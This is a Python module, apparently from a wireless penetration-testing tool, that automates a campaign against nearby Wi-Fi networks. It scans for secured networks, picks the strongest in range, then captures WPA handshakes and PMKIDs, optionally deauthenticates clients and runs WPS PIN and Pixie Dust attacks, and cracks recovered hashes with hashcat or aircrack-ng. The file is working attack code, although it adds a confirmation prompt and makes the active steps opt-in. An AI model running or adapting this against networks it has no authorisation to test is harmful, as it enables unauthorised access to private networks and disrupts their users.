"""Automated multi-target campaign: discover, capture, attack and report.

The campaign is intentionally explicit: it lists the targets it selected and
asks for confirmation (or requires ``--yes``) before any active step. Passive
capture is the default; deauthentication, WPS attacks and cracking are opt-in.
"""

from __future__ import annotations

import sys
from dataclasses import dataclass

import capture as capture_mod
import cracker
import hashcat as hashcat_mod
import interface
import pmkid as pmkid_mod
import report as report_mod
import scanner
import stations as stations_mod
import wps as wps_mod
from utils import ToolError, require_linux, require_root


@dataclass
class CampaignConfig:
    interface: str
    out_dir: str = "captures"
    scan_duration: int = 20
    capture_duration: int = 45
    deauth: bool = False
    band: str | None = None
    max_targets: int = 5
    min_signal: int = -95
    security: str | None = None
    retries: int = 1
    stations: bool = True
    stations_duration: int = 15
    pmkid: bool = False
    pmkid_duration: int = 45
    wps: bool = False
    wps_attack: bool = False
    wps_duration: int = 20
    wps_timeout: int = 300
    wps_pin: str | None = None
    pixie: bool = True
    wordlist: str | None = None
    hashcat: bool = True
    hashcat_mode: str = "22000"
    rules: str | None = None
    hashcat_force: bool = False
    no_monitor: bool = False


def select_targets(networks: list[scanner.Network], cfg: CampaignConfig) -> list[scanner.Network]:
    wanted = cfg.security.lower() if cfg.security else None
    selected: list[scanner.Network] = []
    for net in networks:
        if not net.secured:
            continue
        if net.signal < cfg.min_signal:
            continue
        if wanted and wanted not in f"{net.privacy} {net.auth}".lower():
            continue
        selected.append(net)

    selected.sort(key=lambda net: net.signal, reverse=True)
    if cfg.max_targets > 0:
        selected = selected[: cfg.max_targets]
    return selected


def _confirm(assume_yes: bool) -> bool:
    if assume_yes:
        return True
    if not sys.stdin.isatty():
        raise ToolError(
            "Refusing to start an automated campaign without --yes in a "
            "non-interactive shell."
        )
    try:
        answer = input("\nProceed with this campaign? [y/N]: ").strip().lower()
    except (EOFError, KeyboardInterrupt):
        return False
    return answer in {"y", "yes"}


def _crack_handshake(cap_path, bssid: str, essid: str, cfg: CampaignConfig, rep: report_mod.Report) -> None:
    if not cfg.wordlist:
        return

    if cfg.hashcat and hashcat_mod.available() and hashcat_mod.converter_available():
        try:
            conversion = hashcat_mod.convert(cap_path, cfg.out_dir)
        except ToolError as err:
            print(f"[!] conversion failed: {err}")
            conversion = None

        if conversion is not None and conversion.total:
            print(
                f"[*] hashcat: {conversion.total} hash(es) "
                f"(PMKID={conversion.pmkid}, EAPOL={conversion.eapol})"
            )
            try:
                result = hashcat_mod.crack(
                    conversion.hash_path,
                    cfg.wordlist,
                    mode=cfg.hashcat_mode,
                    rules=cfg.rules,
                    force=cfg.hashcat_force,
                    out_dir=cfg.out_dir,
                )
            except ToolError as err:
                print(f"[!] hashcat failed: {err}")
            else:
                if result.keys:
                    for key in result.keys:
                        print(f"[+] key for {key.essid or essid}: {key.key}")
                        rep.add_key(key.bssid or bssid, key.essid or essid, key.key, "hashcat")
                    return
                print("[-] hashcat: no match in wordlist")

    print("[*] aircrack-ng fallback ...")
    try:
        result = cracker.crack(cap_path, cfg.wordlist, bssid=bssid)
    except ToolError as err:
        print(f"[!] aircrack-ng failed: {err}")
        return
    if result.found and result.key:
        print(f"[+] key for {essid or bssid}: {result.key}")
        rep.add_key(bssid, essid, result.key, "aircrack-ng")
    else:
        print("[-] aircrack-ng: no match in wordlist")


def _phase_pmkid(
    monitor: str,
    cfg: CampaignConfig,
    rep: report_mod.Report,
    target_bssids: set[str] | None = None,
) -> None:
    print("[*] phase 3/5: PMKID capture ...")
    try:
        pm = pmkid_mod.capture_pmkid(
            monitor,
            cfg.pmkid_duration,
            cfg.out_dir,
            bssids=sorted(target_bssids) if target_bssids else None,
        )
    except ToolError as err:
        print(f"[!] PMKID capture failed: {err}")
        return

    rep.add_pmkid(pm)
    print(f"[+] PMKID capture: PMKID={pm.pmkid} EAPOL={pm.eapol} -> {pm.pcapng_path}")

    if not (pm.hash_path and (pm.pmkid or pm.eapol) and cfg.wordlist):
        return
    if not hashcat_mod.available():
        print("[!] hashcat not installed; hash file saved for later")
        return

    try:
        result = hashcat_mod.crack(
            pm.hash_path,
            cfg.wordlist,
            mode=cfg.hashcat_mode,
            rules=cfg.rules,
            force=cfg.hashcat_force,
            out_dir=cfg.out_dir,
        )
    except ToolError as err:
        print(f"[!] hashcat failed: {err}")
        return

    if not result.keys:
        print("[-] no PMKID match in wordlist")
        return
    for key in result.keys:
        print(f"[+] key for {key.essid or key.bssid}: {key.key}")
        rep.add_key(key.bssid, key.essid, key.key, "hashcat-pmkid")


def _phase_wps(
    monitor: str,
    cfg: CampaignConfig,
    rep: report_mod.Report,
    target_bssids: set[str],
) -> None:
    print("[*] phase 4/5: WPS scan ...")
    try:
        found = wps_mod.scan_wps(monitor, cfg.wps_duration)
    except ToolError as err:
        print(f"[!] WPS scan failed: {err}")
        return

    rep.set_wps(found)
    wps_mod.print_table(found)

    if not cfg.wps_attack:
        return

    hits = [
        net
        for net in found
        if net.bssid.lower() in target_bssids and not net.locked
    ]
    if not hits:
        print("[*] no unlocked WPS targets in the selected set")
        return

    for net in hits:
        print(f"[*] WPS attack {net.bssid} ({net.essid or '<hidden>'}) ...")
        try:
            result = wps_mod.attack_wps(
                monitor,
                net.bssid,
                channel=net.channel,
                pin=cfg.wps_pin,
                pixie=cfg.pixie,
                timeout=cfg.wps_timeout,
            )
        except ToolError as err:
            print(f"[!] WPS attack failed: {err}")
            continue

        rep.add_wps_result(result, net.essid)
        if result.pin:
            print(f"[+] WPS PIN: {result.pin}")
        if result.key:
            print(f"[+] WPA PSK: {result.key}")
            rep.add_key(net.bssid, net.essid, result.key, "wps")
        else:
            print("[-] no key recovered from WPS phase")


def _capture_target(
    monitor: str,
    net: scanner.Network,
    cfg: CampaignConfig,
    rep: report_mod.Report,
    index: int,
) -> None:
    print(f"\n=== [{index}] {net.essid or '<hidden>'} ({net.bssid}) ch {net.channel} ===")
    try:
        interface.set_channel(monitor, net.channel)
    except ToolError as err:
        print(f"[!] cannot tune to channel {net.channel}: {err}")
        return

    attempts = max(1, cfg.retries)
    cap = None
    for attempt in range(1, attempts + 1):
        print(f"[*] capture attempt {attempt}/{attempts} ({cfg.capture_duration}s) ...")
        try:
            cap = capture_mod.capture(
                monitor,
                net.bssid,
                net.channel,
                duration=cfg.capture_duration,
                out_dir=cfg.out_dir,
                name=net.essid or net.bssid,
                send_deauth=cfg.deauth,
                stop_on_handshake=True,
            )
        except ToolError as err:
            print(f"[!] capture failed: {err}")
            cap = None
            continue

        if cap.has_handshake:
            break
        print("[-] no handshake yet")

    if cap is None:
        return

    rep.add_capture(cap, net.essid)
    if not cap.has_handshake:
        print("[-] giving up on the handshake for this target")
        return

    print(f"[+] handshake captured ({cap.handshakes})")
    _crack_handshake(cap.cap_path, net.bssid, net.essid, cfg, rep)


def run(
    cfg: CampaignConfig,
    rep: report_mod.Report | None = None,
    assume_yes: bool = False,
) -> report_mod.Report:
    """Execute the full campaign and return the populated report."""
    require_linux("Automated campaign")
    require_root("Automated campaign")
    if rep is None:
        rep = report_mod.Report(cfg.out_dir)

    with interface.MonitorSession(cfg.interface, cfg.no_monitor) as monitor:
        print("[*] phase 1/5: discovery ...")
        networks = scanner.scan(monitor, cfg.scan_duration, cfg.out_dir, band=cfg.band)
        rep.set_scan(networks)
        scanner.print_table(networks)

        targets = select_targets(networks, cfg)
        if not targets:
            print("[!] no eligible targets (secured and above the signal threshold)")
            rep.save()
            return rep

        print(f"\n[*] selected {len(targets)} target(s):")
        for idx, net in enumerate(targets, 1):
            signal = f"{net.signal} dBm" if net.signal < 0 else f"{net.signal}%"
            print(
                f"  {idx}) {net.essid or '<hidden>'}  {net.bssid}  "
                f"ch{net.channel}  {signal}  {net.security}"
            )

        if not _confirm(assume_yes):
            print("[!] campaign cancelled")
            rep.save()
            return rep

        if cfg.deauth:
            print("[!] deauthentication is enabled; targets are briefly disrupted.")

        if cfg.stations:
            print("[*] phase 2/5: client discovery ...")
            try:
                found = stations_mod.scan_stations(
                    monitor,
                    cfg.stations_duration,
                    cfg.out_dir,
                )
            except ToolError as err:
                print(f"[!] client discovery failed: {err}")
            else:
                stations_mod.print_table(found)
                rep.set_stations(found)
                print(f"[*] {len(found)} client(s) observed.")

        if cfg.pmkid:
            _phase_pmkid(
                monitor,
                cfg,
                rep,
                {net.bssid.lower() for net in targets},
            )

        if cfg.wps:
            _phase_wps(
                monitor,
                cfg,
                rep,
                {net.bssid.lower() for net in targets},
            )

        print("[*] phase 5/5: handshake capture and cracking ...")
        for idx, net in enumerate(targets, 1):
            _capture_target(monitor, net, cfg, rep, idx)

    rep.save()
    path = rep.write_markdown()
    print(f"\n[*] report written: {path}")
    return rep
